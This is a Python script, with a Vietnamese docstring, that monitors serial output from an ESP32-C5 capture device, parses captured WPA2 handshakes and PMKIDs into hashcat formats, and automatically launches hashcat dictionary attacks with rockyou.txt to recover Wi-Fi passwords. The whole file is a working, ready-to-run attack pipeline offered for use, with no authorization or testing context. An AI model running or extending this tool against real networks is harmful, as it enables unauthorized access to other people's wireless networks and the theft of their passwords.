#!/usr/bin/env python3
"""
Serial Crack Monitor — đọc output từ C5 qua USB Serial,
tự động parse handshake/PMKID/WPS data và chạy hashcat.

Usage:
    pip install pyserial
    python serial_crack.py --port COM3 --wordlist rockyou.txt
    python serial_crack.py --port /dev/ttyUSB0 --wordlist rockyou.txt

Auto-detect port:
    python serial_crack.py --wordlist rockyou.txt
"""

import argparse
import os
import re
import subprocess
import sys
import tempfile
import threading
import time

try:
    import serial
    import serial.tools.list_ports
except ImportError:
    print("ERROR: pyserial not installed. Run: pip install pyserial")
    sys.exit(1)

# ANSI colors for terminal output
RED    = "\033[31m"
GREEN  = "\033[32m"
YELLOW = "\033[33m"
CYAN   = "\033[36m"
BRIGHT = "\033[1m"
RESET  = "\033[0m"

HASHCAT_BIN  = "hashcat"
DEFAULT_WL   = "rockyou.txt"

# ── State machine for parsing C5 output ──────────────────────────────────────

class HandshakeCollector:
    """Collect handshake from C5 Serial output."""
    def __init__(self):
        self.reset()

    def reset(self):
        self.bssid = self.client = self.ssid = None
        self.anonce = self.snonce = self.mic = self.eapol2 = None
        self.hc22000 = None
        self.complete = False

    def feed(self, line: str) -> bool:
        line = re.sub(r'\033\[[0-9;]*m', '', line).strip()

        # Primary: [HS22000] WPA*02*... on one line
        m = re.search(r'\[HS22000\]\s*(WPA\*02\*\S+)', line)
        if m and not self.complete:
            self.hc22000 = m.group(1).strip()
            parts = self.hc22000.split('*')
            if len(parts) >= 8:
                self.mic = parts[2]; self.bssid = parts[3]
                self.client = parts[4]; self.ssid = parts[5]
                self.anonce = parts[6]; self.eapol2 = parts[7]
            self.complete = True
            return True

        m = re.search(r'\[hs\] BSSID\s*:\s*([0-9A-Fa-f:]{17})', line)
        if m: self.bssid = m.group(1).replace(':','').lower()
        m = re.search(r'\[hs\] Client\s*:\s*([0-9A-Fa-f:]{17})', line)
        if m: self.client = m.group(1).replace(':','').lower()
        m = re.search(r'\[hs\] SSID\s*:\s*(.+)', line)
        if m: self.ssid = m.group(1).strip().encode().hex()
        m = re.search(r'\[hs\] ANonce\s*:\s*([0-9A-Fa-f]{64})', line)
        if m: self.anonce = m.group(1).lower()
        m = re.search(r'\[hs\] MIC\s*:\s*([0-9A-Fa-f]{32})', line)
        if m: self.mic = m.group(1).lower()
        m = re.search(r'\[hs\] EAPOL2\s*:\s*([0-9A-Fa-f]+)', line)
        if m: self.eapol2 = m.group(1).lower()

        if all([self.bssid, self.client, self.anonce, self.mic, self.eapol2]) and not self.complete:
            ssid_hex = self.ssid or ""
            self.hc22000 = f"WPA*02*{self.mic}*{self.bssid}*{self.client}*{ssid_hex}*{self.anonce}*{self.eapol2}*02"
            self.complete = True
            return True
        return False


class PmkidCollector:
    def __init__(self):
        self.reset()

    def reset(self):
        self.pmkid  = None
        self.bssid  = None
        self.client = None
        self.ssid   = None
        self.complete = False

    def feed(self, line: str) -> bool:
        line = re.sub(r'\033\[[0-9;]*m', '', line).strip()

        # hashcat format line: pmkid*bssid*client*ssid_hex
        m = re.search(r'\[hs\] hashcat:\s*([0-9a-f]+)\*([0-9a-f]+)\*([0-9a-f]+)\*([0-9a-f]*)', line)
        if m:
            self.pmkid  = m.group(1)
            self.bssid  = m.group(2)
            self.client = m.group(3)
            self.ssid   = m.group(4)
            if not self.complete:
                self.complete = True
                return True

        # Individual PMKID line
        m = re.search(r'\[hs\] PMKID:\s*([0-9a-f]{32})', line)
        if m: self.pmkid = m.group(1)

        m = re.search(r'\[hs\] BSSID:\s*([0-9A-Fa-f:]{17})', line)
        if m: self.bssid = m.group(1).replace(':','').lower()

        m = re.search(r'\[hs\] Client:\s*([0-9A-Fa-f:]{17})', line)
        if m: self.client = m.group(1).replace(':','').lower()

        return False


# ── Hashcat runners ───────────────────────────────────────────────────────────

def run_hashcat_22000(hs: HandshakeCollector, wordlist: str):
    """hashcat -m 22000 (WPA2 handshake)"""
    if hs.hc22000:
        line = hs.hc22000
    elif hs.anonce and hs.mic and hs.eapol2:
        ssid_hex = hs.ssid or ""
        line = f"WPA*02*{hs.mic}*{hs.bssid}*{hs.client}*{ssid_hex}*{hs.anonce}*{hs.eapol2}*02"
    else:
        print(f"{RED}[hashcat] Missing EAPOL2 — cannot build hc22000{RESET}")
        return

    print(f"\n{CYAN}[hashcat] hc22000: {line[:60]}...{RESET}")
    with tempfile.NamedTemporaryFile(mode='w', suffix='.hc22000', delete=False) as f:
        f.write(line + "\n")
        hfile = f.name

    args = [HASHCAT_BIN, "-m", "22000", "-a", "0",
            "--status", "--status-timer=10",
            "--outfile-format=2",
            hfile, wordlist, "--force"]
    print(f"{CYAN}[hashcat] Running: {' '.join(args)}{RESET}")
    _run_and_print(args, hfile)


def run_hashcat_16800(pm: PmkidCollector, wordlist: str):
    """hashcat -m 16800 (PMKID)"""
    line = f"{pm.pmkid}*{pm.bssid}*{pm.client}*{pm.ssid or ''}"
    print(f"\n{CYAN}[hashcat] PMKID hash: {line}{RESET}")

    with tempfile.NamedTemporaryFile(mode='w', suffix='.pmkid', delete=False) as f:
        f.write(line + "\n")
        hfile = f.name

    args = [HASHCAT_BIN, "-m", "16800", "-a", "0",
            "--status", "--status-timer=10",
            "--outfile-format=2",
            hfile, wordlist, "--force"]

    print(f"{CYAN}[hashcat] Running: {' '.join(args)}{RESET}")
    _run_and_print(args, hfile)


def _run_and_print(args, hfile):
    try:
        proc = subprocess.Popen(args, stdout=subprocess.PIPE,
                                stderr=subprocess.STDOUT, text=True)
        cracked = None
        for line in proc.stdout:
            line = line.rstrip()
            if line:
                print(f"  {line}")
            # Detect cracked password
            if ":" in line and not line.startswith("[") and not line.startswith("Session"):
                parts = line.split(":")
                if len(parts) >= 2 and not line.startswith("Status"):
                    candidate = parts[-1].strip()
                    if candidate and len(candidate) >= 8:
                        cracked = candidate

        proc.wait()
        if cracked:
            print(f"\n{GREEN}{BRIGHT}[CRACKED] Password: {cracked}{RESET}\n")
        elif proc.returncode == 0:
            print(f"\n{YELLOW}[hashcat] Not found in wordlist{RESET}\n")
        else:
            print(f"\n{RED}[hashcat] Exit code {proc.returncode}{RESET}\n")
    except FileNotFoundError:
        print(f"{RED}[hashcat] hashcat not found. Install hashcat and add to PATH.{RESET}")
        print(f"  Hash file saved: {hfile}")
    except Exception as e:
        print(f"{RED}[hashcat] Error: {e}{RESET}")
    finally:
        try: os.unlink(hfile)
        except: pass


# ── Serial monitor ────────────────────────────────────────────────────────────

def find_c5_port():
    """Auto-detect ESP32-C5 USB port."""
    ports = list(serial.tools.list_ports.comports())
    for p in ports:
        desc = (p.description or "").lower()
        if any(x in desc for x in ["cp210", "ch340", "ch341", "ftdi", "esp32", "usb serial"]):
            return p.device
    if ports:
        return ports[0].device
    return None


def monitor(port: str, baud: int, wordlist: str, hashcat: str):
    global HASHCAT_BIN
    HASHCAT_BIN = hashcat

    print(f"{CYAN}[serial] Opening {port} @ {baud}{RESET}")
    try:
        ser = serial.Serial(port, baud, timeout=1)
    except Exception as e:
        print(f"{RED}[serial] Cannot open {port}: {e}{RESET}")
        sys.exit(1)

    print(f"{GREEN}[serial] Connected. Waiting for C5 output...{RESET}")
    print(f"  Wordlist: {wordlist}")
    print(f"  Hashcat:  {hashcat}")
    print()

    hs_collector  = HandshakeCollector()
    pm_collector  = PmkidCollector()

    while True:
        try:
            raw = ser.readline()
            if not raw:
                continue
            line = raw.decode("utf-8", errors="replace").rstrip()
            if not line:
                continue

            # Print all C5 output with timestamp
            ts = time.strftime("%H:%M:%S")
            print(f"[{ts}] {line}")

            # Feed to collectors
            if hs_collector.feed(line):
                print(f"\n{GREEN}{BRIGHT}>>> HANDSHAKE CAPTURED! Starting hashcat...{RESET}")
                t = threading.Thread(
                    target=run_hashcat_22000,
                    args=(hs_collector, wordlist),
                    daemon=True
                )
                t.start()
                hs_collector = HandshakeCollector()  # reset for next capture

            if pm_collector.feed(line):
                print(f"\n{GREEN}{BRIGHT}>>> PMKID CAPTURED! Starting hashcat...{RESET}")
                t = threading.Thread(
                    target=run_hashcat_16800,
                    args=(pm_collector, wordlist),
                    daemon=True
                )
                t.start()
                pm_collector = PmkidCollector()  # reset

        except serial.SerialException as e:
            print(f"{RED}[serial] Error: {e}{RESET}")
            time.sleep(1)
        except KeyboardInterrupt:
            print(f"\n{YELLOW}[serial] Stopped{RESET}")
            ser.close()
            break


# ── Main ──────────────────────────────────────────────────────────────────────

if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="C5 Serial Crack Monitor")
    ap.add_argument("--port",     help="Serial port (auto-detect if omitted)")
    ap.add_argument("--baud",     type=int, default=115200)
    ap.add_argument("--wordlist", default=DEFAULT_WL,
                    help=f"Wordlist path (default: {DEFAULT_WL})")
    ap.add_argument("--hashcat",  default=HASHCAT_BIN,
                    help="Path to hashcat binary")
    args = ap.parse_args()

    port = args.port or find_c5_port()
    if not port:
        print(f"{RED}No serial port found. Use --port COM3 (Windows) or --port /dev/ttyUSB0 (Linux){RESET}")
        sys.exit(1)

    if not os.path.exists(args.wordlist):
        print(f"{YELLOW}Warning: wordlist not found at '{args.wordlist}'{RESET}")
        print("  Hashcat will still run but may fail. Download rockyou.txt first.")
        print()

    monitor(port, args.baud, args.wordlist, args.hashcat)
